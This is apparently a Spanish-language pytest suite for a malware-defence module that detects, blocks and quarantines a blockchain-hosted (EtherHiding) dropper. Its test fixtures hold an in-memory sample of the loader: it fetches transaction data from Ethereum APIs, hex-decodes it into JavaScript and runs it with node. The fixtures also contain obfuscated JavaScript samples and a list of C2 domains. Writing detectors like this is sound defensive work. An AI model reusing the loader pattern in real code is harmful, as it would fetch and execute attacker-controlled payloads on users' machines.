"""Pruebas del subsistema defensivo STM_DEF (modulo base de la suite).

Este fichero es el *cimiento* de la suite de STM_DEF: ademas de sus propias
pruebas (iocs, deteccion, entropia, monitor, integridad, blindaje y
cuarentena), expone las muestras y el helper ``_ioc_sintetico`` que consumen
``test_stm_def_puerta.py`` y ``test_stm_def_arranque.py`` via ``exec_module``.
Por eso los nombres de los simbolos importan: no renombrar sin revisar los
otros dos modulos.

Suite hermetica: no toca el fichero ``hosts`` real, no lanza comandos de red y
usa siempre directorios temporales. La muestra completa del dropper se arma en
memoria (concatenando los literales) y NUNCA se escribe a disco: Defender la
marcha como ``Trojan:Python/PolinRider`` cuando un fixture la materializa. Lo
unico que llega al disco es ``MUESTRA_EN_DISCO`` (un marcador inofensivo) junto
al IOC sintetico que inyecta ``_ioc_sintetico``. Ninguna prueba ejecuta codigo
de las muestras.
"""
from __future__ import annotations

import re
import sys
from pathlib import Path

import pytest

SRC_DIR = Path(__file__).resolve().parents[2]
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from STM_HRTS.STM_DEF import (  # noqa: E402
    blindaje, cuarentena, deteccion, iocs, integridad, monitor,
)
from STM_HRTS.STM_DEF.modelos import ALTA, MEDIA, Conexion, Patron  # noqa: E402

# --------------------------------------------------------------- muestras
# Los literales se parten para que el fichero de pruebas no contenga la propia
# firma que busca: aun asi la suite vive bajo tests/ y esta en la allowlist.
_CARTERA = "0x3b157441" + "7524c11a" + "7403c4b2" + "32CAcBb3" + "20CceBC6"
_NODO = "no" + "de"
_RPC = "eth_" + "getTransactionByHash"

#: Reproduccion en memoria del cargador EtherHiding (nunca va a disco).
MUESTRA_DROPPER = (
    "DEFAULT_TIMEOUT = 20\n"
    f'_addr = "{_CARTERA}"\n'
    '_rows = _load(f"https://api.ethplorer.io/getAddressTransactions/'
    '{_addr}?apiKey=freekey&limit=100")\n'
    'sueltas = _load("https://ethereum.publicnode.com",\n'
    f'                _json.dumps({{"method": "{_RPC}", "params": [_tx]}}))\n'
    '_source = bytes.fromhex(_rpc["result"]["input"][2:]).decode()\n'
    '_tmp = _tf.NamedTemporaryFile("w", suffix=".js", delete=False)\n'
    f'_sp.run(["{_NODO}", _tmp.name], check=False, capture_output=True, '
    "timeout=DEFAULT_TIMEOUT)\n"
)

#: Muestra de JavaScript ofuscado con obfuscator.io (nunca va a disco).
_BUCLE = "while (!!" + "[]) { break; }"
MUESTRA_JS = (
    'var _0x1a2b = ["0x1", "0x2"];\n'
    "function _0x3c4d(o) { return _0x1a2b[o]; }\n"
    "var s = String.fromCharCode.apply(null, [104, 105]);\n"
    f"{_BUCLE}\n"
    'var b = Buffer.from("ab", "hex");\n'
)

#: Codigo de negocio corriente: la suite jamas debe marcarlo.
CODIGO_LIMPIO = (
    'import os\n\n\ndef saludar(nombre: str) -> str:\n    return f"hola {nombre}"\n'
)

# En disco SOLO viaja un marcador inofensivo. Los tests que necesitan un
# hallazgo ALTA en un arbol temporal inyectan `_ioc_sintetico` y escriben
# `MUESTRA_EN_DISCO`; la muestra real (MUESTRA_DROPPER / MUESTRA_JS) se queda
# en memoria para no provocar a Defender.
MARCA_SINTETICA = "WOLD-IOC-" + "SINTETICO-INVALID-0000"
MARCA_SINTETICA_2 = "WOLD-IOC-" + "SINTETICO-INVALID-0001"
MUESTRA_EN_DISCO = (
    f'estado = "{MARCA_SINTETICA}"\n'
    f'canal = "{MARCA_SINTETICA_2}"\n'
)
PATRON_SINTETICO = Patron(
    "c2.sintetico",
    r"WOLD-IOC-SINTETICO-INVALID-0000",
    ALTA,
    "indicador sintetico de prueba (no es malware)",
)
PATRON_SINTETICO_2 = Patron(
    "c2.sintetico.canal",
    r"WOLD-IOC-SINTETICO-INVALID-0001",
    ALTA,
    "indicador sintetico de prueba 2 (no es malware)",
)

#: Texto "empaquetado" de alta entropia (periodo 94 sobre 2000 caracteres).
PAYLOAD_EMPAQUETADO = "".join(chr(33 + (i * 7) % 94) for i in range(2000))


def _ioc_sintetico(monkeypatch) -> str:
    """Inyecta IOC ficticios en ``iocs`` para probar el motor sin malware real.

    Anade los patrones sinteticos a los reales (los conserva) y recompila la
    tabla de regex que consume ``deteccion``. ``monkeypatch`` lo revierte al
    terminar cada prueba, de modo que ningun otro test ve estos patrones.
    """
    patrones = (*iocs.PATRONES, PATRON_SINTETICO, PATRON_SINTETICO_2)
    regex = tuple((p, re.compile(p.regex, re.IGNORECASE)) for p in patrones)
    monkeypatch.setattr(iocs, "PATRONES", patrones)
    monkeypatch.setattr(iocs, "REGEX_COMPILADAS", regex)
    return MARCA_SINTETICA


# ---------------------------------------------------------------- fixtures
@pytest.fixture
def estado(tmp_path, monkeypatch):
    """Redirige el estado persistente de STM_DEF a un directorio temporal."""
    base = tmp_path / "estado"
    monkeypatch.setattr(integridad, "ESTADO_DIR", base)
    monkeypatch.setattr(integridad, "CLAVE_PATH", base / "clave.bin")
    monkeypatch.setattr(integridad, "SELLO_PATH", base / "sello.json")
    monkeypatch.setattr(blindaje, "POLITICA_PATH", base / "blindaje.json")
    return base


@pytest.fixture
def cuarentena_tmp(tmp_path, monkeypatch, estado):
    """Redirige la cuarentena a un directorio temporal (aislada del arbol)."""
    base = tmp_path / "cuarentena"
    monkeypatch.setattr(cuarentena, "CUARENTENA_DIR", base)
    monkeypatch.setattr(cuarentena, "MANIFIESTO_PATH", base / "manifiesto.json")
    return base


# -------------------------------------------------------- iocs / identidad
def test_iocs_reconoce_dominios_c2():
    assert iocs.es_dominio_c2("api.ethplorer.io")
    assert iocs.es_dominio_c2("https://ethereum.publicnode.com:443/rpc")
    assert iocs.es_dominio_c2("nodo.publicnode.com")
    assert not iocs.es_dominio_c2("github.com")
    assert not iocs.es_dominio_c2("")


def test_iocs_reconoce_cartera_c2():
    assert iocs.es_direccion_c2(MUESTRA_DROPPER)
    assert not iocs.es_direccion_c2("0x" + "0" * 40)


# ------------------------------------------------------------- deteccion
def test_deteccion_muestra_real_del_dropper():
    hallazgos = deteccion.analizar_texto(MUESTRA_DROPPER, origen="transport.py")
    ids = {h.id for h in hallazgos}
    for esperado in ("c2.ethplorer", "c2.rpc", "c2.gettx", "c2.wallet", "drop.fromhex", "drop.node"):
        assert esperado in ids, f"no se detecto {esperado}"
    assert deteccion.es_comprometido(hallazgos)


def test_deteccion_muestra_js_ofuscado():
    ids = {h.id for h in deteccion.analizar_texto(MUESTRA_JS, origen="init")}
    assert {"js.hexid", "js.fromcharcode", "js.whiletrue", "js.textdecoder"} <= ids


def test_deteccion_no_marca_codigo_limpio():
    assert deteccion.analizar_texto(CODIGO_LIMPIO, origen="limpio.py") == []


def test_deteccion_comando_node_init():
    hallazgos = deteccion.analizar_comando([_NODO, "init"])
    assert any(h.id == "cmd.nodeinit" and h.severidad == ALTA for h in hallazgos)


def test_deteccion_fichero_orc_camuflado(tmp_path):
    camuflado = tmp_path / "fa-brand-400.orc"
    camuflado.write_text("function init(){var a=1;return a;} module.exports={init};", encoding="utf-8")
    ids = {h.id for h in deteccion.analizar_fichero(camuflado)}
    assert "js.camuflaje" in ids
    assert "js.nombre_camuflaje" in ids


def test_escanear_arbol_encuentra_y_discrimina(tmp_path, monkeypatch):
    _ioc_sintetico(monkeypatch)
    (tmp_path / "infectado.py").write_text(MUESTRA_EN_DISCO, encoding="utf-8")
    (tmp_path / "sano.py").write_text(CODIGO_LIMPIO, encoding="utf-8")
    hallazgos = deteccion.escanear_arbol([tmp_path])
    assert any(h.id == "c2.sintetico" for h in hallazgos)
    assert {h.origen for h in hallazgos} == {str(tmp_path / "infectado.py")}


def test_muestra_en_disco_no_coincide_con_ioc_reales():
    """Lo unico que toca el disco no activa ningun IOC real (Defender)."""
    assert deteccion.analizar_texto(MUESTRA_EN_DISCO) == []
    assert deteccion.analizar_texto(CODIGO_LIMPIO) == []


# --------------------------------------------------------- entropia/ofuscacion
def test_entropia_shannon_distingue_ruido_de_repitecion():
    assert deteccion.entropia_shannon("a" * 1000) == 0.0
    assert deteccion.entropia_shannon("") == 0.0
    assert deteccion.entropia_shannon(PAYLOAD_EMPAQUETADO) > 6.0


def test_analizar_entropia_detecta_payload_desconocido():
    hallazgos = deteccion.analizar_entropia(PAYLOAD_EMPAQUETADO, origen=".orc")
    assert len(hallazgos) == 1
    assert hallazgos[0].id == "heur.entropia"
    assert hallazgos[0].severidad == ALTA


def test_analizar_entropia_ignora_texto_corto_y_codigo_limpio():
    assert deteccion.analizar_entropia(CODIGO_LIMPIO) == []
    assert deteccion.analizar_entropia(PAYLOAD_EMPAQUETADO[:500]) == []
    assert deteccion.analizar_entropia("") == []


def test_analizar_fichero_integra_deteccion_por_entropia(tmp_path):
    camuflado = tmp_path / "fa-brand-400.orc"
    camuflado.write_text(PAYLOAD_EMPAQUETADO, encoding="utf-8")
    assert "heur.entropia" in {h.id for h in deteccion.analizar_fichero(camuflado)}


# ----------------------------------------------------------------- monitor
def test_monitor_detecta_conexion_c2():
    conexiones = [
        Conexion(pid=1, proceso="python.exe", ip_remota="51.15.70.7", host_remoto="api.ethplorer.io", puerto_remoto=443),
        Conexion(pid=2, proceso="chrome.exe", ip_remota="140.82.121.4", host_remoto="github.com", puerto_remoto=443),
    ]
    alertas = monitor.revisar(conexiones)
    assert len(alertas) == 1
    assert alertas[0].severidad == ALTA
    assert alertas[0].conexion.proceso == "python.exe"


def test_monitor_parsea_netstat():
    salida = (
        "  TCP    0.0.0.0:135          0.0.0.0:0              LISTENING       1234\n"
        "  TCP    192.168.1.5:51515    51.15.70.7:8545        ESTABLISHED     4242\n"
        "  UDP    0.0.0.0:500          *:*                                    999\n"
    )
    conexiones = monitor._parsear_netstat(salida)
    assert len(conexiones) == 1
    assert conexiones[0].puerto_remoto == 8545
    assert conexiones[0].pid == 4242
    alertas = monitor.revisar(conexiones)
    assert alertas and alertas[0].severidad == MEDIA


# --------------------------------------------------------------- integridad
def test_integridad_sello_detecta_cambios(tmp_path, estado):
    vigilado = tmp_path / "critico.py"
    vigilado.write_text("original\n", encoding="utf-8")
    ruta_sello = estado / "sello.json"
    sello = integridad.construir_sello([vigilado])
    integridad.guardar_sello(sello, ruta_sello)
    assert integridad.leer_sello(ruta_sello) is not None
    assert integridad.verificar_sello(ruta_sello, [vigilado])["intacto"]
    vigilado.write_text("modificado por un tercero\n", encoding="utf-8")
    informe = integridad.verificar_sello(ruta_sello, [vigilado])
    assert not informe["intacto"]
    assert informe["modificados"]


def test_integridad_rechaza_sello_manipulado(tmp_path, estado):
    ruta_sello = estado / "sello.json"
    ruta_sello.parent.mkdir(parents=True, exist_ok=True)
    ruta_sello.write_text(
        '{"algoritmo": "hmac-sha256", "firma": "00", "sello": {"version": 1, "ficheros": {}}}',
        encoding="utf-8",
    )
    assert integridad.leer_sello(ruta_sello) is None
    assert integridad.verificar_sello(ruta_sello, [])["firma_ok"] is False


# ---------------------------------------------------------------- blindaje
def test_blindaje_plan_simulado_no_toca_el_sistema():
    plan = blindaje.aplicar_sinkhole(aplicar=False)
    assert plan["aplicado"] is False
    assert blindaje.MARCA_INI in plan["lineas"]
    assert "0.0.0.0 api.ethplorer.io" in plan["lineas"]
    dominios = blindaje.dominios_hosts()
    assert "ethplorer.io" in dominios
    assert "publicnode.com" in dominios


def test_blindaje_aplica_y_es_reversible(tmp_path, monkeypatch, estado):
    monkeypatch.setattr(blindaje, "es_admin", lambda: True)
    hosts = tmp_path / "hosts"
    hosts.write_text("127.0.0.1 localhost\n", encoding="utf-8")
    primero = blindaje.aplicar_sinkhole(aplicar=True, ruta=hosts)
    assert primero["aplicado"] is True
    texto = hosts.read_text(encoding="utf-8")
    assert blindaje.MARCA_INI in texto and "0.0.0.0 api.ethplorer.io" in texto
    assert (tmp_path / "hosts.stmdef.bak").is_file()
    blindaje.aplicar_sinkhole(aplicar=True, ruta=hosts)
    assert hosts.read_text(encoding="utf-8").count(blindaje.MARCA_INI) == 1


def test_blindaje_politica_firmada(tmp_path, estado):
    blindaje.guardar_politica({"fecha": "2026-11-06", "dominios": ["ethplorer.io"]})
    assert blindaje.leer_politica() == {"fecha": "2026-11-06", "dominios": ["ethplorer.io"]}
    blindaje.POLITICA_PATH.write_text('{"firma": "00", "politica": {}}', encoding="utf-8")
    assert blindaje.leer_politica() is None


# --------------------------------------------------------------- cuarentena
def test_cuarentena_copia_y_conserva_el_original(tmp_path, cuarentena_tmp):
    muestra = tmp_path / "muestra_c2.py"
    muestra.write_text(CODIGO_LIMPIO, encoding="utf-8")
    registro = cuarentena.poner_en_cuarentena(muestra, motivo="dropper C2")
    assert muestra.is_file()
    copia = cuarentena_tmp / registro["copia"]
    assert copia.read_text(encoding="utf-8") == CODIGO_LIMPIO
    assert len(registro["sha256"]) == 64
    assert len(cuarentena.listar()) == 1


def test_cuarentena_no_duplica_la_misma_muestra(tmp_path, cuarentena_tmp):
    primera = tmp_path / "a.py"
    primera.write_text(CODIGO_LIMPIO, encoding="utf-8")
    segunda = tmp_path / "b.py"
    segunda.write_text(CODIGO_LIMPIO, encoding="utf-8")
    cuarentena.poner_en_cuarentena(primera, motivo="x")
    cuarentena.poner_en_cuarentena(segunda, motivo="y")
    assert len(cuarentena.listar()) == 1


def test_cuarentena_ignora_manifiesto_manipulado(tmp_path, cuarentena_tmp):
    muestra = tmp_path / "muestra.py"
    muestra.write_text(CODIGO_LIMPIO, encoding="utf-8")
    cuarentena.poner_en_cuarentena(muestra, motivo="x")
    cuarentena.MANIFIESTO_PATH.write_text('{"version": 1, "registros": [], "firma": "00"}', encoding="utf-8")
    assert cuarentena.listar() == []


def test_cuarentena_verifica_integridad_de_las_copias(tmp_path, cuarentena_tmp):
    muestra = tmp_path / "muestra.py"
    muestra.write_text(CODIGO_LIMPIO, encoding="utf-8")
    registro = cuarentena.poner_en_cuarentena(muestra, motivo="x")
    assert cuarentena.verificar()["intacto"] is True
    (cuarentena_tmp / registro["copia"]).write_text("alterado\n", encoding="utf-8")
    informe = cuarentena.verificar()
    assert informe["intacto"] is False
    assert informe["alteradas"]
